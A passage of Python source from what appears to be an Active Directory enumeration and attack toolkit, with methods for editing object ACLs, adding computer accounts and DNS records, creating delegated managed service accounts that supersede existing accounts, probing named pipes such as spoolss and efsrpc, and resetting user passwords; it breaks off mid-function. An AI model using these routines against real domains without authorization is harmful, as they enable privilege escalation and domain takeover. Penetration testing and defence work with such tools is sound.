		target_entries = self.get_domainobject(identity=targetidentity, properties=['objectSid', 'distinguishedName', 'sAMAccountName','nTSecurityDescriptor'], sd_flag=0x04, no_cache=True)
		
		target_dn = None
		target_sAMAccountName = None
		target_SID = None
		target_security_descriptor = None
		
		if len(target_entries) == 0:
			logging.error('[Remove-DomainObjectACL] Target Identity object not found in domain')
			return
		elif len(target_entries) > 1:
			logging.error("[Remove-DomainObjectACL] More then one target identity found")
			return

		target_dn = target_entries[0].get("dn") #target_DN
		target_sAMAccountName = target_entries[0].get("attributes").get("sAMAccountName") #target_sAMAccountName
		target_SID = target_entries[0].get("attributes").get("objectSid") #target_SID
		target_security_descriptor = target_entries[0].get("raw_attributes").get("nTSecurityDescriptor")[0]

		logging.info(f'[Remove-DomainObjectACL] Found target identity: {target_dn if target_dn else target_sAMAccountName}')
		
		if ace is not None:
			dacledit = DACLedit(
				self.ldap_server, self.ldap_session, self.root_dn,
				target_sAMAccountName, target_SID, target_dn, target_security_descriptor,
				None, None, None, ace_type, rights, rights_guid, inheritance,
			)
			return dacledit.remove_exact(ace)

		# verify if principalidentity exists
		principal_entries = self.get_domainobject(identity=principalidentity, properties=['objectSid', 'distinguishedName', 'sAMAccountName'])
		
		principal_dn = None
		principal_sAMAccountName = None
		principal_SID = None

		if len(principal_entries) == 0:
			logging.debug('[Remove-DomainObjectAcl] Principal not found. Searching in Well Known SIDs...')
			well_known_obj = resolve_WellKnownSID(principalidentity)
			principal_sAMAccountName = well_known_obj.get("sAMAccountName")
			principal_SID = well_known_obj.get("objectSid")
			if principal_SID:
				logging.debug("[Remove-DomainObjectAcl] Found in well known SID: %s" % principal_SID)
			else:
				logging.error('[Remove-DomainObjectACL] Principal Identity object not found in domain')
				return
		elif len(principal_entries) > 1:
			logging.error("[Remove-DomainObjectACL] More then one principal identity found")
			return

		principal_dn = principal_entries[0].get("dn") if principal_entries else principal_dn #principal_DN
		principal_sAMAccountName = principal_entries[0].get("attributes").get("sAMAccountName") if principal_entries else principal_sAMAccountName #principal_sAMAccountName
		principal_SID = principal_entries[0].get("attributes").get("objectSid") if principal_entries else principal_SID #principal_SID

		logging.info(f'[Remove-DomainObjectACL] Found principal identity: {principal_dn if principal_dn else principal_sAMAccountName}')
		
		dacledit = DACLedit(
				self.ldap_server,
				self.ldap_session,
				self.root_dn,
				target_sAMAccountName,
				target_SID,
				target_dn,
				target_security_descriptor,
				principal_sAMAccountName,
				principal_SID,
				principal_dn,
				ace_type,
				rights,
				rights_guid,
				inheritance
			)
		return dacledit.remove()

	def add_domainobjectacl(self, targetidentity, principalidentity, rights="fullcontrol", rights_guid=None, ace_type="allowed", inheritance=False):
		# verify if target identity exists
		DACLedit = _lazy('DACLedit')
		target_entries = self.get_domainobject(identity=targetidentity, properties=['objectSid', 'distinguishedName', 'sAMAccountName','nTSecurityDescriptor'], sd_flag=0x04, no_cache=True)
		
		target_dn = None
		target_sAMAccountName = None
		target_SID = None
		
		if len(target_entries) == 0:
			logging.error('[Add-DomainObjectACL] Target Identity object not found in domain')
			return
		elif len(target_entries) > 1:
			logging.error("[Add-DomainObjectACL] More then one target identity found")
			return

		target_dn = target_entries[0].get("dn") #target_DN
		target_sAMAccountName = target_entries[0].get("attributes").get("sAMAccountName") #target_sAMAccountName
		target_SID = target_entries[0].get("attributes").get("objectSid") #target_SID
		target_security_descriptor = target_entries[0].get("raw_attributes").get("nTSecurityDescriptor")[0]

		logging.info(f'[Add-DomainObjectACL] Found target identity: {target_dn if target_dn else target_sAMAccountName}')
		
		# verify if principalidentity exists
		principal_entries = self.get_domainobject(identity=principalidentity, properties=['objectSid', 'distinguishedName', 'sAMAccountName'])
		
		principal_dn = None
		principal_sAMAccountName = None
		principal_SID = None

		if len(principal_entries) == 0:
			logging.debug('[Add-DomainObjectAcl] Principal not found. Searching in Well Known SIDs...')
			well_known_obj = resolve_WellKnownSID(principalidentity)
			principal_sAMAccountName = well_known_obj.get("sAMAccountName")
			principal_SID = well_known_obj.get("objectSid")
			if principal_SID:
				logging.debug("[Add-DomainObjectAcl] Found in well known SID: %s" % principal_SID)
			else:
				logging.error('[Add-DomainObjectACL] Principal Identity object not found in domain')
				return
		elif len(principal_entries) > 1:
			logging.error("[Add-DomainObjectACL] More then one principal identity found")
			return

		principal_dn = principal_entries[0].get("dn") if principal_entries else principal_dn #principal_DN
		principal_sAMAccountName = principal_entries[0].get("attributes").get("sAMAccountName") if principal_entries else principal_sAMAccountName #principal_sAMAccountName
		principal_SID = principal_entries[0].get("attributes").get("objectSid") if principal_entries else principal_SID #principal_SID

		logging.info(f'[Add-DomainObjectACL] Found principal identity: {principal_dn if principal_dn else principal_sAMAccountName}')
		
		dacledit = DACLedit(
				self.ldap_server,
				self.ldap_session,
				self.root_dn,
				target_sAMAccountName,
				target_SID,
				target_dn,
				target_security_descriptor,
				principal_sAMAccountName,
				principal_SID,
				principal_dn,
				ace_type,
				rights,
				rights_guid,
				inheritance
			)
		success = dacledit.write()
		if success:
			logging.info(f'[Add-DomainObjectACL] Success! Added ACL to {target_dn if target_dn else target_sAMAccountName}')
			return True
		else:
			logging.error(f'[Add-DomainObjectACL] Failed to add ACL to {target_dn if target_dn else target_sAMAccountName}')
			return False

	def remove_domaincomputer(self, computer_name, args=None):
		SamrObject = _lazy('SamrObject')
		if computer_name[-1] != '$':
			computer_name += '$'

		entries = self.get_domaincomputer(identity=computer_name, properties=['distinguishedName', 'sAMAccountName'])
		if not entries:
			logging.error("[Remove-DomainComputer] Computer %s not found in domain" % computer_name)
			return False
		elif len(entries) > 1:
			logging.error("[Remove-DomainComputer] Multiple computers found, use a more specific identifier")
			return False

		computer_dn = entries[0]["attributes"]["distinguishedName"]
		sam_name = entries[0]["attributes"]["sAMAccountName"]

		try:
			if self.conn.use_ldaps or self.conn.use_adws:
				logging.debug("[Remove-DomainComputer] Deleting computer via LDAPS")
				succeed = self.ldap_session.delete(computer_dn)
				if not succeed:
					logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Remove-DomainComputer] Failed deleting {computer_name} ({self.ldap_session.result['description']})")
					return False
			else:
				logging.debug("[Remove-DomainComputer] Deleting computer via SAMR")
				samrobj = SamrObject(connection=self.conn, port=445)
				dce = samrobj.connect(self.dc_ip)
				domain_handle = samrobj.open_handle(dce)
				samrobj.delete_computer(dce, domain_handle, sam_name)
		except Exception as e:
			logging.error(str(e))
			return False

		logging.info("[Remove-DomainComputer] Successfully deleted %s." % computer_name)
		return True

	def set_domaindnsrecord(self, recordname, recordaddress, zonename=None, oldaddress=None, timeout=15):
		if zonename:
			zonename = zonename.lower()
		else:
			zonename = self.domain.lower()
			logging.debug("[Set-DomainDNSRecord] Using current domain %s as zone name" % zonename)

		if DNS_UTIL.is_node_dn(recordname):
			node_dns = [recordname]
		else:
			entries = self.get_domaindnsrecord(identity=recordname, zonename=zonename, properties=['distinguishedName', 'name'], no_cache=True)
			node_dns = list(dict.fromkeys(entry['attributes']['distinguishedName'] for entry in entries or [] if entry.get('attributes', {}).get('distinguishedName')))
		if not node_dns:
			logging.error("[Set-DomainDNSRecord] No record found")
			return False
		if len(node_dns) > 1:
			logging.error("[Set-DomainDNSRecord] More than one DNS node matches %s. Use the distinguished name instead" % recordname)
			return False
		node_dn = node_dns[0]

		node = self.get_domainobject(identity=node_dn, searchbase=node_dn, search_scope=ldap3.BASE, properties=['distinguishedName', 'dnsRecord'], no_cache=True, raw=True)
		if len(node) != 1:
			logging.error("[Set-DomainDNSRecord] Could not read %s" % node_dn)
			return False
		stored = node[0].get('raw_attributes', {}).get('dnsRecord') or []

		a_records = DNS_UTIL.a_records(stored)
		if not a_records:
			logging.error("[Set-DomainDNSRecord] No A record exists yet. Nothing to modify")
			return False
		if oldaddress:
			matching = [item for item in a_records if item[2] == oldaddress]
			if not matching:
				logging.error("[Set-DomainDNSRecord] No A record with address %s at %s" % (oldaddress, node_dn))
				return False
			target_index, target, _ = matching[0]
		elif len(a_records) > 1:
			logging.error("[Set-DomainDNSRecord] %s has %d A records. Specify the address to replace with -OldAddress" % (node_dn, len(a_records)))
			return False
		else:
			target_index, target, _ = a_records[0]

		logging.debug(f"[Set-DomainDNSRecord] Updating dns record {node_dn} to {recordaddress}")
		target['Serial'] = DNS_UTIL.get_next_serial(self.nameserver, self.dc_ip, zonename, True, timeout)
		target['Data'] = DNS_RPC_RECORD_A()
		target['Data'].fromCanonical(recordaddress)
		records = [target.getData() if index == target_index else record for index, record in enumerate(stored)]

		succeeded = self.ldap_session.modify(node_dn, {'dnsRecord': [(ldap3.MODIFY_REPLACE, records)]})
		if not succeeded:
			logging.error(self.ldap_session.result['message'])
			return False
		logging.info('[Set-DomainDNSRecord] Success! modified attribute for target record %s' % node_dn)
		return True

	def add_domaindnsrecord(self, recordname=None, recordaddress=None, zonename=None, basedn=None, no_cache=False, legacy=False, forest=False, args=None, timeout=15):
		recordname = args.recordname if args and hasattr(args, 'recordname') else recordname
		recordaddress = args.recordaddress if args and hasattr(args, 'recordaddress') else recordaddress
		zonename = args.zonename if args and hasattr(args, 'zonename') else zonename
		if zonename:
			zonename = zonename.lower()
		else:
			zonename = self.domain.lower()
			logging.debug("[Add-DomainDNSRecord] Using current domain %s as zone name" % zonename)
		basedn = args.basedn if args and hasattr(args, 'basedn') else basedn
		forest = args.forest if args and hasattr(args, 'forest') else forest
		legacy = args.legacy if args and hasattr(args, 'legacy') else legacy
		no_cache = args.no_cache if args and hasattr(args, 'no_cache') else no_cache

		if not basedn:
			zones = self.get_domaindnszone(identity=zonename, properties=['name', 'distinguishedName'], forest=forest, legacy=legacy, no_cache=no_cache)
			if len(zones) == 0:
				logging.warning("[Add-DomainDNSRecord] No zones found")
				return
			elif len(zones) > 1:
				logging.warning("[Add-DomainDNSRecord] More than one zone found")
				return
			basedn = zones[0]['attributes']['distinguishedName']
			zonename = zones[0]['attributes']['name']

		recordname = DNS_UTIL.relative_name(recordname, zonename)
		if not recordname:
			logging.error("[Add-DomainDNSRecord] Record name must not be empty or the zone itself")
			return False

		# addtype is A record = 1
		addtype = 1
		DNS_UTIL.get_next_serial(self.nameserver, self.dc_ip, zonename, True, timeout)
		node_data = {
				'name': recordname
				}
		object_class = ['dnsNode']

		logging.debug("[Add-DomainDNSRecord] Creating DNS record structure")
		record = DNS_UTIL.new_record(addtype, DNS_UTIL.get_next_serial(self.nameserver, self.dc_ip, zonename, True), recordaddress)
		record_dn = 'DC=%s,%s' % (recordname, basedn)
		node_data['dnsRecord'] = [record.getData()]

		logging.debug(f"[Add-DomainDNSRecord] Base DN: {basedn}")
		logging.debug(f"[Add-DomainDNSRecord] Zone Name: {zonename}")
		logging.debug(f"[Add-DomainDNSRecord] Record Name: {recordname}")
		logging.debug(f"[Add-DomainDNSRecord] Record Address: {recordaddress}")
		logging.debug(f"[Add-DomainDNSRecord] Record DN: {record_dn}")
		succeeded = self.ldap_session.add(record_dn, object_class, node_data)
		if not succeeded:
			logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Add-DomainDNSRecord] Failed adding DNS record to domain ({self.ldap_session.result['description']})")
			return False
		else:
			logging.info('[Add-DomainDNSRecord] Success! Created new record with dn %s' % record_dn)
			return True

	def get_domaindmsa(self, identity=None, properties=None, searchbase=None, no_cache=False, no_vuln_check=False, raw=False, args=None):
		def_props = [
			'objectSid',
			'distinguishedName',
			'sAMAccountName',
			'dNSHostName',
			'msDS-ManagedAccountPrecededByLink',
			'msDS-DelegatedMSAState',
			'msDS-GroupMSAMembership',
			'msDS-AllowedToActOnBehalfOfOtherIdentity',
			'servicePrincipalName'
		]
		
		properties = args.properties if args and hasattr(args, 'properties') else properties
		if properties is None:
			properties = def_props
		searchbase = args.searchbase if args and hasattr(args, 'searchbase') else searchbase
		no_cache = args.no_cache if args and hasattr(args, 'no_cache') else no_cache
		no_vuln_check = args.no_vuln_check if args and hasattr(args, 'no_vuln_check') else no_vuln_check
		raw = args.raw if args and hasattr(args, 'raw') else raw
		if identity is None and args and hasattr(args, 'identity') and args.identity:
			identity = args.identity

		entries = self.get_domainobject(
			identity=identity, 
			properties=properties,
			ldap_filter="(objectClass=msDS-DelegatedManagedServiceAccount)",
			searchbase=searchbase, 
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw
		)
		for entry in entries:
			msa_group = entry.get("attributes", {}).get("msDS-GroupMSAMembership")
			if msa_group:
				if isinstance(msa_group, list):
					entry["attributes"]["msDS-GroupMSAMembership"] = [
						self.convertfrom_sid(item) for item in msa_group
					]
				else:
					entry["attributes"]["msDS-GroupMSAMembership"] = self.convertfrom_sid(msa_group)
			allowed_on_behalf = entry.get("attributes", {}).get("msDS-AllowedToActOnBehalfOfOtherIdentity")
			if allowed_on_behalf:
				if isinstance(allowed_on_behalf, list):
					entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = [
						self.convertfrom_sid(item) for item in allowed_on_behalf
					]
				else:
					entry["attributes"]["msDS-AllowedToActOnBehalfOfOtherIdentity"] = self.convertfrom_sid(allowed_on_behalf)
		logging.debug(f"[Get-DomainDMSA] Found {len(entries)} object(s) with dmsa attribute")
		return entries

	def add_domaindmsa(self, identity=None, supersededaccount=None, principals_allowed_to_retrieve_managed_password=None, dnshostname=None, hidden=False, basedn=None, args=None):
		MSA = _lazy('MSA')
		if identity is None and args and hasattr(args, 'identity'):
			identity = args.identity
		supersededaccount = args.supersededaccount if args and hasattr(args, 'supersededaccount') else supersededaccount
		principals_allowed_to_retrieve_managed_password = args.principals_allowed_to_retrieve_managed_password if args and hasattr(args, 'principals_allowed_to_retrieve_managed_password') else principals_allowed_to_retrieve_managed_password
		dnshostname = args.dnshostname if args and hasattr(args, 'dnshostname') and args.dnshostname else dnshostname
		hidden = args.hidden if args and hasattr(args, 'hidden') else hidden
		basedn = args.basedn if args and hasattr(args, 'basedn') else basedn
		whitelisted_sids = ["S-1-1-0"]
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.add_domaindmsa(identity=ident, supersededaccount=supersededaccount, principals_allowed_to_retrieve_managed_password=principals_allowed_to_retrieve_managed_password, dnshostname=dnshostname, hidden=hidden, basedn=basedn, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None

		if not identity:
			raise ValueError("[Add-DomainDMSA] -Identity is required")
		
		parent_dn_entries = f"CN=Managed Service Accounts,{self.root_dn}"
		if basedn:
			if is_dn(basedn):
				parent_dn_entries = basedn
			else:
				logging.warning(f"[Add-DomainDMSA] Invalid basedn format: {basedn}")
				return False
		
		try:
			dmsa_attrs = {
				'objectClass': [
					'msDS-DelegatedManagedServiceAccount'
				],
				'objectCategory': f'CN=ms-DS-Delegated-Managed-Service-Account,{self.schema_dn}',
				'sAMAccountName': f"{identity}$" if not identity.endswith('$') else identity,
				'cn': identity,
				'userAccountControl': 4096,  # WORKSTATION_TRUST_ACCOUNT
				'dNSHostName': f"{identity}.{self.conn.get_domain()}" if not dnshostname else dnshostname,
				'msDS-SupportedEncryptionTypes': 28, # RC4-HMAC,AES128,AES256
				'msDS-ManagedPasswordInterval': 30,
				'msDS-DelegatedMSAState': DMSA_DELEGATED_MSA_STATE.RESET.value
			}
			
			if principals_allowed_to_retrieve_managed_password:
				principal_entries = self.get_domainobject(
					identity=principals_allowed_to_retrieve_managed_password,
					properties=['objectSid']
				)
			
				if len(principal_entries) == 0:
					logging.error(f"[Add-DomainDMSA] Principal {principals_allowed_to_retrieve_managed_password} not found")
					return False
				elif len(principal_entries) > 1:
					logging.error(f"[Add-DomainDMSA] More than one principal {principals_allowed_to_retrieve_managed_password} found")
					return False
					
				principal_sid = principal_entries[0].get("attributes", {}).get("objectSid")
				if not principal_sid:
					logging.error(f"[Add-DomainDMSA] Principal {principals_allowed_to_retrieve_managed_password} has no objectSid")
					return False
				whitelisted_sids.append(principal_sid)
				msa_membership = MSA.create_msamembership(principal_sid)
				dmsa_attrs['msDS-GroupMSAMembership'] = msa_membership

			if supersededaccount:
				if not is_dn(supersededaccount):
					logging.debug(f"[Add-DomainDMSA] Superseded account {supersededaccount} is not a DN, searching for it")
					target = self.get_domainobject(identity=supersededaccount, properties=['distinguishedName'])
					if len(target) == 0:
						logging.error(f"[Add-DomainDMSA] Superseded account {supersededaccount} not found")
						return False
					elif len(target) > 1:
						logging.error(f"[Add-DomainDMSA] More than one superseded account {supersededaccount} found")
						return False
					else:
						superseded_dn = target[0].get("attributes", {}).get("distinguishedName")
						if not superseded_dn:
							logging.error(f"[Add-DomainDMSA] Superseded account {supersededaccount} has no distinguished name")
							return False
						else:
							logging.debug(f"[Add-DomainDMSA] Found superseded account {superseded_dn}")
				else:
					superseded_dn = supersededaccount
				dmsa_attrs['msDS-ManagedAccountPrecededByLink'] = superseded_dn
				dmsa_attrs['msDS-DelegatedMSAState'] = DMSA_DELEGATED_MSA_STATE.COMPLETE_MIGRATION.value

			dmsa_dn = f"CN={identity},{parent_dn_entries}"
			logging.debug(f"[Add-DomainDMSA] Creating DMSA account at {dmsa_dn}")
			for attr in dmsa_attrs:
				logging.debug(f"{attr}:{dmsa_attrs[attr]}")
				
			result = self.ldap_session.add(
				dmsa_dn, 
				None,  
				dmsa_attrs
			)

			if not result:
				logging.error(f"[Add-DomainDMSA] Failed to create DMSA: {self.ldap_session.result}")
				return False
			
			logging.info(f"[Add-DomainDMSA] Successfully created DMSA account {identity}")
			
			if hidden:
				raise NotImplementedError("[Add-DomainDMSA] Hidden DMSA accounts are not supported yet")
				username = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami
				entries = self.get_domainobject(identity=username, properties=['objectSid'])
				if len(entries) == 0:
					logging.error(f"[Add-DomainDMSA] Current user {username} not found")
					return False
				elif len(entries) > 1:
					logging.error(f"[Add-DomainDMSA] More than one current user {username} found")
					return False
				current_user_sid = entries[0].get("attributes", {}).get("objectSid")
				
				if not current_user_sid:
					logging.error(f"[Add-DomainDMSA] Current user {username} has no objectSid")
					return False

				entries = self.get_domainobject(identity=dmsa_dn, properties=['ntSecurityDescriptor'], sd_flag=0x05)
				if len(entries) == 0:
					logging.error(f"[Add-DomainDMSA] DMSA account {dmsa_dn} not found")
					return False
				elif len(entries) > 1:
					logging.error(f"[Add-DomainDMSA] More than one DMSA account {dmsa_dn} found")
					return False
				sec_desc = entries[0].get("attributes", {}).get("ntSecurityDescriptor")
				
				if isinstance(sec_desc, list):
					sec_desc = sec_desc[0]
				elif isinstance(sec_desc, str):
					sec_desc = sec_desc.encode('utf-8')

				if not sec_desc:
					logging.error(f"[Add-DomainDMSA] DMSA account {dmsa_dn} has no ntSecurityDescriptor")
					return False

				whitelisted_sids.append(current_user_sid)
				new_sec_desc = MSA.set_hidden_secdesc(
					sec_desc=sec_desc,
					whitelisted_sids=whitelisted_sids
				)

				succeeded = self.ldap_session.modify(dmsa_dn, {'ntSecurityDescriptor': [(ldap3.MODIFY_REPLACE, [new_sec_desc])]})
				if not succeeded:
					logging.error(f"[Add-DomainDMSA] Failed to set hidden DMSA account {dmsa_dn}")
					return False
				else:
					logging.info(f"[Add-DomainDMSA] Successfully set hidden DMSA account {dmsa_dn}")

			return True
		except Exception as e:
			if self.args.stack_trace:
				raise e
			logging.error(f"[Add-DomainDMSA] Error creating DMSA: {str(e)}")
			return False

	def remove_domaindmsa(self, identity=None, searchbase=None, args=None):
		if identity is None and args and hasattr(args, 'identity'):
			identity = args.identity
		searchbase = args.searchbase if args and hasattr(args, 'searchbase') else searchbase
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.remove_domaindmsa(identity=ident, searchbase=searchbase, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		if not identity:
			raise ValueError("[Remove-DomainDMSA] -Identity is required")

		if not is_dn(identity):
			logging.debug(f"[Remove-DomainDMSA] DMSA account {identity} is not a DN, searching for it")
			entries = self.get_domaindmsa(
				identity=identity, 
				properties = ['objectSid','distinguishedName'],
				searchbase=searchbase,
				no_cache=True
			)
			if len(entries) == 0:
				logging.error(f"[Remove-DomainDMSA] DMSA account {identity} not found")
				return False
			elif len(entries) > 1:
				logging.error(f"[Remove-DomainDMSA] More than one DMSA account {identity} found")
				return False
			entry_dn = entries[0].get("attributes", {}).get("distinguishedName")
		else:
			entry_dn = identity

		if not entry_dn:
			logging.error(f"[Remove-DomainDMSA] DMSA account {identity} has no distinguished name")
			return False

		logging.warning(f"[Remove-DomainDMSA] Removing DMSA account {identity}")
		succeeded = self.ldap_session.delete(entry_dn)
		if not succeeded:
			logging.error(f"[Remove-DomainDMSA] Failed to remove DMSA account {identity}")
			return False
		
		logging.info(f"[Remove-DomainDMSA] Successfully removed DMSA account {identity}")
		return True

	def add_domaincomputer(self, computer_name=None, computer_pass=None, no_password=False, basedn=None, args=None):
		SamrObject = _lazy('SamrObject')
		computer_name = args.computername if args and hasattr(args, 'computername') else computer_name
		computer_pass = args.computerpass if args and hasattr(args, 'computerpass') else computer_pass
		no_password = args.no_password if args and hasattr(args, 'no_password') else no_password

		if computer_name[-1] != '$':
			computer_name += '$'

		if computer_pass is None and not no_password:
			chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789'
			computer_pass = ''.join(random.choices(chars, k=32))

		computer_hostname = computer_name[:-1]

		try:
			if self.conn.use_ldaps or self.conn.use_adws:
				logging.debug("[Add-DomainComputer] Adding computer via LDAPS")
				
				parent_dn = f"CN=Computers,{self.root_dn}"
				if basedn:
					parent_dn = basedn
				if hasattr(args, 'basedn') and args.basedn:
					entries = self.get_domainobject(identity=args.basedn, properties=['distinguishedName'])
					if not entries:
						logging.error(f"[Add-DomainComputer] {args.basedn} could not be found in the domain")
						return False
					elif len(entries) > 1:
						logging.error("[Add-DomainComputer] More than one object found for BaseDN")
						return False
					parent_dn = entries[0]["attributes"]["distinguishedName"]

				computer_dn = "CN=%s,%s" % (computer_hostname, parent_dn)
				spns = [
					'HOST/%s' % computer_hostname,
					'HOST/%s.%s' % (computer_hostname, self.domain),
					'RestrictedKrbHost/%s' % computer_hostname,
					'RestrictedKrbHost/%s.%s' % (computer_hostname, self.domain),
				]
				uac_value = 0x1000 | (0x20 if no_password else 0)
				ucd = {
					'dnsHostName': '%s.%s' % (computer_hostname, self.domain),
					'userAccountControl': uac_value,
					'servicePrincipalName': spns,
					'sAMAccountName': computer_name,
				}
				if not no_password:
					ucd['unicodePwd'] = ('"%s"' % computer_pass).encode('utf-16-le')

				object_class = ['computer']

				succeed = self.ldap_session.add(computer_dn, object_class, ucd)
				if not succeed:
					logging.error(self.ldap_session.result['message'] if self.args.debug else f"[Add-DomainComputer] Failed adding {computer_name} ({self.ldap_session.result['description']})")
					return False
			else:
				samrobj = SamrObject(connection=self.conn, port=445)
				dce = samrobj.connect(self.dc_ip)
				domain_handle = samrobj.open_handle(dce)
				samrobj.add_computer(dce, domain_handle, computer_name, computer_pass, no_password)
		except Exception as e:
			logging.error(f"[Add-DomainComputer] Error adding computer {computer_name}: {str(e)}")
			return False

		if no_password:
			logging.info("[Add-DomainComputer] Successfully added machine account %s without a password." % computer_name)
		else:
			logging.info("[Add-DomainComputer] Successfully added machine account %s with password %s." % (computer_name, computer_pass))

		return True

	def get_namedpipes(self, args=None, timeout=None, max_threads=None):
		"""
		Get named pipes from a target computer using parallel processing
		
		Args:
			args: Command line arguments
			timeout: Connection timeout in seconds (default: 5)
			max_threads: Maximum number of concurrent threads to use (default: 10)
			
		Returns:
			List of dictionaries containing pipe information
		"""
		import concurrent.futures
		import time

		if timeout is None:
			timeout = getattr(args, 'timeout', None) if args is not None else None
			if timeout is None:
				timeout = 5
		if max_threads is None:
			max_threads = getattr(args, 'max_threads', None) if args is not None else None
			if max_threads is None:
				max_threads = getattr(args, 'threads', None) if args is not None else None
			if max_threads is None:
				max_threads = 10
		
		host = ""
		host_inp = args.computer if args and hasattr(args, 'computer') and args.computer else (args.computername if args and hasattr(args, 'computername') else None)
		host = self._resolve_host(host_inp, getattr(args, 'server', None) if args else None)

		if not host:
			logging.error('[Get-NamedPipes] Host not found')
			return

		entries = []
		binding_params = {
				'lsarpc': {
					'stringBinding': r'ncacn_np:%s[\PIPE\lsarpc]' % host,
					'protocol': 'MS-LSAD/MS-LSAT',
					'description': 'Local Security Authority (LSA) Remote Protocol',
					},
				'efsr': {
					'stringBinding': r'ncacn_np:%s[\PIPE\efsrpc]' % host,
					'protocol': 'MS-EFSR',
					'description': 'Encrypting File System Remote (EFSRPC) Protocol',
					},
				'samr': {
					'stringBinding': r'ncacn_np:%s[\PIPE\samr]' % host,
					'protocol': 'MS-SAMR',
					'description': 'Security Account Manager (SAM) Remote Protocol',
					},
				'lsass': {
					'stringBinding': r'ncacn_np:%s[\PIPE\lsass]' % host,
					'protocol': 'N/A',
					'description': 'N/A',
					},
				'netlogon': {
					'stringBinding': r'ncacn_np:%s[\PIPE\netlogon]' % host,
					'protocol': 'MS-NRPC',
					'description': 'Netlogon Remote Protocol',
					},
				'spoolss': {
					'stringBinding': r'ncacn_np:%s[\PIPE\spoolss]' % host,
					'protocol': 'MS-RPRN',
					'description': 'Print System Remote Protocol',
					},
				'DAV RPC SERVICE': {
					'stringBinding': r'ncacn_np:%s[\PIPE\DAV RPC SERVICE]' % host,
					'protocol': 'WebClient',
					'description': 'WebDAV WebClient Service',
					},
				'netdfs': {
					'stringBinding': r'ncacn_np:%s[\PIPE\netdfs]' % host,
					'protocol': 'MS-DFSNM',
					'description': 'Distributed File System (DFS)',
					},
				'atsvc': {
					'stringBinding': r'ncacn_np:%s[\PIPE\atsvc]' % host,
					'protocol': 'ATSvc',
					'description': 'Microsoft AT-Scheduler Service',
					},
				}
		
		# Create a cache for pipe check results to avoid duplicate checks
		pipe_check_cache = {}
		pipe_cache_lock = threading.Lock()
		
		def check_pipe(pipe_name):
			"""Helper function to check a single pipe with timeout and caching"""
			start_time = time.time()
			
			# Create a unique entry for each check
			entry = {
				"Name": pipe_name,
				"Protocol": binding_params[pipe_name]['protocol'],
				"Description": binding_params[pipe_name]['description'],
				"Authenticated": None
			}
			
			# Check if we have this result cached
			with pipe_cache_lock:
				cached_auth = pipe_check_cache.get(pipe_name)
			if cached_auth is not None:
				entry["Authenticated"] = cached_auth
				return {"attributes": dict(entry)}
			
			# First try unauthenticated
			auth_required = True
			conn_result = self.conn.connectRPCTransport(
				host=host, 
				stringBindings=binding_params[pipe_name]['stringBinding'], 
				auth=False, 
				set_authn=True,
				timeout=timeout
			)
			
			if conn_result:
				try:
					# No authentication required
					entry["Authenticated"] = f'{bcolors.WARNING}No{bcolors.ENDC}'
					auth_required = False
					with pipe_cache_lock:
						pipe_check_cache[pipe_name] = entry["Authenticated"]
				finally:
					try:
						conn_result.disconnect()
					except Exception:
						pass
			
			# If first attempt failed, try authenticated
			if auth_required:
				conn_result = self.conn.connectRPCTransport(
					host=host, 
					stringBindings=binding_params[pipe_name]['stringBinding'], 
					set_authn=True,
					timeout=timeout
				)
				
				if conn_result:
					try:
						entry["Authenticated"] = f'{bcolors.OKGREEN}Yes{bcolors.ENDC}'
						with pipe_cache_lock:
							pipe_check_cache[pipe_name] = entry["Authenticated"]
					finally:
						try:
							conn_result.disconnect()
						except Exception:
							pass
				else:
					# Pipe not accessible or doesn't exist
					return None
			
			if time.time() - start_time > timeout:
				logging.debug(f"[Get-NamedPipes] Pipe check for {pipe_name} timed out after {timeout} seconds")
			
			return {"attributes": dict(entry)}
		
		# If checking a specific pipe
		if args.name:
			if args.name in list(binding_params.keys()):
				result = check_pipe(args.name)
				if result:
					entries.append(result)
			else:
				logging.error("[Get-NamedPipes] Pipe not found")
				return
		else:
			# Process all pipes in parallel
			with concurrent.futures.ThreadPoolExecutor(max_workers=max_threads) as executor:
				# Submit all pipe checks
				future_to_pipe = {executor.submit(check_pipe, pipe): pipe for pipe in binding_params.keys()}
				
				# Process results as they complete
				for future in concurrent.futures.as_completed(future_to_pipe):
					pipe = future_to_pipe[future]
					try:
						result = future.result()
						if result:
							entries.append(result)
					except Exception as exc:
						logging.debug(f"[Get-NamedPipes] Pipe {pipe} check failed with: {exc}")

		return entries

	def set_domainuserpassword(self, identity, accountpassword, oldpassword=None, args=None):
		ADWSError = _lazy('ADWSError')
		SamrObject = _lazy('SamrObject')
		identity_values = self._resolve_identity_values(identity, args)
		if len(identity_values) > 1:
			results = []
			for ident in identity_values:
				results.append(self.set_domainuserpassword(ident, accountpassword, oldpassword=oldpassword, args=args))
			return all(result is True for result in results)
		identity = identity_values[0] if identity_values else None
		entries = self.get_domainuser(identity=identity, properties=['distinguishedName','sAMAccountName'])
		if len(entries) == 0:
			logging.error(f'[Set-DomainUserPassword] No principal object found in domain')
			return False
		elif len(entries) > 1:
			logging.error(f'[Set-DomainUserPassword] Multiple principal objects found in domain. Use specific identifier')
			return False
		identity_dn = entries[0]["attributes"]["distinguishedName"]
		sam_name = entries[0]["attributes"]["sAMAccountName"]
		logging.info(f'[Set-DomainUserPassword] Principal {identity_dn} found in domain')

		if self.conn.use_adws:
			try:
				if oldpassword:
					logging.debug(f"[Set-DomainUserPassword] Using ADWS ChangePassword for {sam_name}")
					succeed = self.ldap_session.change_password(identity_dn, oldpassword, accountpassword)
				else:
					logging.debug(f"[Set-DomainUserPassword] Using ADWS SetPassword for {sam_name}")
					succeed = self.ldap_session.set_password(identity_dn, accountpassword)
				if succeed:
					logging.info(f'[Set-DomainUserPassword] Password has been successfully changed for user {sam_name}')
					return True
				else:
					return False
			except ADWSError as e:
				logging.error(f'[Set-DomainUserPassword] Failed to change password for {sam_name}: {e}')
				return False
		elif self.conn.use_ldaps:
